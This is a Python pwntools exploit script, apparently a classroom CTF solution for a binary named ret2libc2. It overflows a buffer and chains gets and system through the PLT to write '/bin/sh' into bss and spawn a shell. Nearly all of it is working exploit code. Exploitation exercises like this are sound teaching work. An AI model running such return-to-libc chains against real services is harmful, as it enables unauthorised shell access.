#!/usr/bin/env python3
"""ret2libc2：无 /bin/sh，先用 gets 把字符串写入 bss，再调用 system。"""
from pwn import context, process, flat, p32

from common import OFFSET_32, load, checksec_hint, find_gadget

context.arch = "i386"
context.log_level = "info"

elf, path = load("ret2libc2")
print("[*] checksec:\n" + checksec_hint(elf))

gets_plt = elf.plt["gets"]
system_plt = elf.plt["system"]
buf2 = elf.sym["buf2"]

# 课堂原题的 pop ebx; ret 位于 PLT 附近：0x0804843d
# 若换用自己的编译产物，可用 find_gadget(elf, "5bc3") 重新查找
pop_ebx = 0x0804843D
print(f"[*] gets@plt={gets_plt:#x} system@plt={system_plt:#x} buf2={buf2:#x} pop_ebx={pop_ebx:#x}")

payload = flat([
    b"A" * OFFSET_32,
    gets_plt, pop_ebx, buf2,      # gets(buf2)
    system_plt, 0xDEADBEEF, buf2, # system(buf2)
])

io = process(path)
# 注意：本题实际提示是 "What do you think ?"，不是 RET2LIBC
io.sendlineafter(b"What do you think ?", payload)
io.sendline(b"/bin/sh\x00")
io.sendline(b"id")
print("[*] shell 测试输出:", io.recvline(timeout=2))
io.interactive()
